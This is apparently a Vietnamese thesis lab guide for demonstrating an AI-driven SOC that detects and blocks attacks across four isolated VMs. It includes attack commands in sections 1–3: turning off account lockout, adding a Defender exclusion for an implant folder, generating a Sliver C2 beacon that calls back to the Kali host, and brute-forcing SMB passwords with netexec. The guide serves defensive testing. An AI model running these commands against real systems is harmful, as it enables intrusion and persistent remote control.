# Hướng dẫn demo trực tiếp – tấn công thật trên lab 4 VM

Tài liệu này hướng dẫn chạy demo live với **tấn công thật từ Kali** theo đúng hai
kịch bản của đồ án (C2 beacon HTTP và dò mật khẩu), dùng đường duyệt có người cho ca
ngoài miền. Nó đi kèm các thay đổi code trên nhánh `feat/lab-live-response-demo`.

> Lab này là môi trường kín, 4 máy ảo, phục vụ đồ án. Mọi công cụ tấn công chỉ chạy
> trong lab, không nhắm tới bất kỳ hệ thống nào khác.

Cửa sổ phân tích 300 giây, ngưỡng và gói mô hình **giữ nguyên** như báo cáo. Không
huấn luyện lại, không đổi ngưỡng.

---

## 0. Vai trò 4 VM và địa chỉ (chỉnh theo `endpoint.json` của bạn)

| VM | Vai trò | Địa chỉ ví dụ |
| --- | --- | --- |
| SOC-AI | Wazuh, SOC-AI service, n8n, relay + bot Telegram | 192.168.58.147 |
| WIN11-TARGET | Nạn nhân: Agent, Sysmon, Executor; beacon C2 gọi ra, bị dò mật khẩu | 10.20.0.10 |
| NET-SENSOR | Suricata quan sát lưu lượng | — |
| Kali | Kẻ tấn công + đích HTTP/C2 | 10.40.0.10:8081 |

---

## 1. Chuẩn bị WIN11-TARGET (làm một lần)

Chạy PowerShell **Administrator**:

```powershell
# Cho phép SMB để dò mật khẩu thật từ Kali sinh được Event 4625/4624 LogonType 3
Enable-NetFirewallRule -DisplayGroup 'File and Printer Sharing'

# Tắt khóa tài khoản tự động để chuỗi dò không bị Windows chặn trước khi SOC-AI thấy
net accounts /lockoutthreshold:0

# Cho phép implant C2 chạy: thêm ngoại lệ Defender đúng thư mục chứa implant
Add-MpPreference -ExclusionPath 'C:\lab\implant'

# Xác nhận Sysmon vẫn ghi Event 3 (network) và Wazuh Agent đang active
Get-Service Sysmon64, 'Wazuh*'
```

> Tắt khóa tài khoản chỉ để demo. Nói rõ với hội đồng đây là cấu hình lab.

---

## 2. Kali – kịch bản C2 beacon thật (Sliver)

Sliver là framework C2 mã nguồn mở. Dùng listener **HTTP** (không HTTPS) để Suricata
đọc được giao dịch.

```bash
# Cài (Kali): tải bản phát hành chính thức từ github.com/BishopFox/sliver
# Khởi động server và tạo listener HTTP trên đúng cổng đích của lab
sliver > http -L 10.40.0.10 -l 8081

# Sinh implant cho Windows, beacon có jitter khớp miền huấn luyện
# Mục tiêu: ~8 request mỗi cửa sổ 5 phút, khoảng cách 2–10 giây
sliver > generate beacon --http 10.40.0.10:8081 --seconds 20 --jitter 10 --os windows --save /tmp/lab_beacon.exe
```

Chép `lab_beacon.exe` vào `C:\lab\implant` trên WIN11 rồi chạy. Đây là implant thật
gọi về Kali; ta chỉ **hạ nhịp** xuống đúng mức mô hình đã học.

**Mẹo chỉnh nhịp (làm ở 17/12):** nếu một cửa sổ sinh quá nhiều request, tăng
`--seconds`; nếu quá ít, giảm. Mục tiêu là hệ thống tự chặn ổn định (xem mục 5).

> Nếu Sliver khó dựng kịp, dùng kịch bản gốc đã kiểm chứng:
> `traffic/Invoke-LabTraffic.ps1 -Profile jitter -PeerIp 10.40.0.10 -Port 8081 ...`
> trên WIN11 với `traffic/lab_http_server.py` trên Kali. Đây là đường lui chắc chắn.

---

## 3. Kali – kịch bản dò mật khẩu thật (netexec)

```bash
# Dò mật khẩu tài khoản cục bộ qua SMB (sinh 4625 nhiều lần rồi 4624 khi đúng)
netexec smb 10.20.0.10 -u datn_lab01 -p /tmp/wordlist.txt --local-auth
```

Để chuỗi kết thúc bằng một lần đăng nhập **thành công** (gắn được SID đích), đặt mật
khẩu đúng ở cuối wordlist.

**Lưu ý quan trọng về miền dữ liệu:** mô hình học từ đăng nhập console (LogonType 2)
ngay trên WIN11. Dò từ Kali là **LogonType 3**, nên `remote_logon_ratio` nhảy lên 1.0
và mô hình gắn cờ `outside_development_feature_support`. Đây là điều **đã lường
trước**: ca sẽ ra ASSISTED và được duyệt tay (mục 6). Nếu muốn ca tự khớp miền, dùng
đường lui: chạy `scripts/run_training_account.ps1` ngay trên WIN11 (LogonType 2).

---

## 4. Bật đường duyệt thật trên Telegram

Cấp cho bot một khóa riêng chỉ có quyền duyệt. Thêm khóa `approver` vào cấu hình
credential của dịch vụ điều khiển (ví dụ trong gói cấu hình riêng), chuỗi ngẫu nhiên
≥ 32 ký tự, khác mọi khóa khác, rồi khởi động lại dịch vụ với **cùng `state_dir` cũ**.
Khóa `approver` không tính vào dấu ràng buộc chính sách/mô hình, nên thêm, đổi hay bỏ
khóa này không làm lỗi `policy/model configuration changed` và không cần state mới
(baseline, checkpoint, dữ liệu cũ giữ nguyên). Relay không cần đổi gì. Rồi chạy bot với:

```bash
python3 notifications/bot.py \
  --token-file /opt/datn/secrets/bot.token \
  --state /opt/datn/state/bot.sqlite3 \
  --chat-id -1001234567890 --kien-id <id> --thinh-id <id> \
  --stream /opt/datn/state/relay.sqlite3 /opt/datn/state/control.sqlite3 \
  --control-url https://10.40.0.10:8443 \
  --control-ca /opt/datn/private/ca.crt \
  --approver-token-file /opt/datn/secrets/approver.token
```

Khi có `--approver-token-file`, thẻ sự cố hiện thêm nút **Duyệt và cấp tác vụ (thật)**,
**Từ chối** và **Gỡ chặn / hoàn tác sớm**. Chỉ hai Telegram ID đã cấu hình bấm được.

---

## 5. Diễn biến demo (xem kịch bản chi tiết trong tài liệu kế hoạch)

Trước giờ, trên SOC-AI:

```bash
python3 deploy/demo-healthcheck.py --private /opt/datn/private \
  --port wazuh=10.20.0.10:1514 --port executor=10.20.0.10:8443 \
  --port kali=10.40.0.10:8081 --n8n-readiness http://127.0.0.1:15678
python3 deploy/labctl.py --private /opt/datn/private arm
```

1. Khởi động beacon (mục 2) và dò mật khẩu (mục 3) **ngay sau mốc cửa sổ** (ví dụ
   x3:30 hoặc x8:30) để rút ngắn thời gian chờ còn ~2,5 phút.
2. Ca **C2 trong miền** đủ điều kiện → **tự chặn** (`AI_AUTO_LAB`). Nếu beacon ra
   ngoài miền → ASSISTED, duyệt tay bằng nút **Duyệt** (hoặc `labctl approve-c2`).
3. Ca **Account** → luôn chờ duyệt. Người trực bấm **Duyệt** trên Telegram; bot gọi
   `review-account` rồi `approve-account`, khóa đúng SID.
4. Minh họa **ca lành**: beacon `benign` hoặc API hợp lệ → không sinh tác vụ.
5. **Gỡ chặn sớm**: bấm nút **Gỡ chặn / hoàn tác sớm**, hoặc để TTL tự hết.
6. Sau demo, đọc thời gian từng khâu:

```bash
python3 deploy/demo-metrics.py --control-db /opt/datn/state/control.sqlite3
```

Duyệt ngoài miền bằng dòng lệnh (nếu không dùng Telegram):

```bash
python3 deploy/labctl.py --private /opt/datn/private review-c2 --incident INC-...
python3 deploy/labctl.py --private /opt/datn/private approve-c2 \
  --incident INC-... --ip 10.40.0.10 --evidence-sha256 <digest> \
  --accept-out-of-distribution-risk
python3 deploy/labctl.py --private /opt/datn/private rollback --operation <operation_id>
```

---

## 6. Giữa các lần diễn tập và trước khi đóng băng

Trên WIN11 (Administrator): `powershell -File windows\Reset-DatnDemo.ps1`
Trên Linux (SOC-AI, NET-SENSOR, Kali): `sudo chronyc makestep` để đồng bộ giờ.
Sau một lần chạy sạch, chụp snapshot "sẵn sàng demo" cho **cả 4 VM** rồi đóng băng.

---

## 7. Rủi ro và đường lui

| Rủi ro | Đường lui |
| --- | --- |
| Beacon ra ngoài miền, C2 không tự chặn | Duyệt tay (nút Duyệt / approve-c2); đây vẫn là câu chuyện an toàn đúng thiết kế |
| Dò mật khẩu từ Kali chưa ổn (tối 17/12) | Lùi về `run_training_account.ps1` tại chỗ trên WIN11 |
| Lab trục trặc khi trình bày | Chiếu video quay sẵn; mọi biên nhận và mã băm có trong phụ lục |
| Giờ các VM lệch sau snapshot | Chạy mục 6 trước khi arm |

---

## 8. Việc còn để lại (chưa làm trong đợt này)

- **Giải thích bằng SHAP (mục 8 kế hoạch):** chưa làm vì cần nạp thêm thư viện vào
  dịch vụ và kiểm thử kỹ. Tạm thời thẻ Telegram đã liệt kê đủ p, R, nguồn quan sát và
  mã kỹ thuật MITRE; bản SHAP nên để sau buổi bảo vệ.
- **PowerShell chưa chạy được trong CI** (máy build không có PowerShell): phần nhận
  danh sách hoàn tác sớm trong `Invoke-Executor.ps1` và `Reset-DatnDemo.ps1` cần kiểm
  thử trên WIN11 trong buổi chạy thử 17/12.
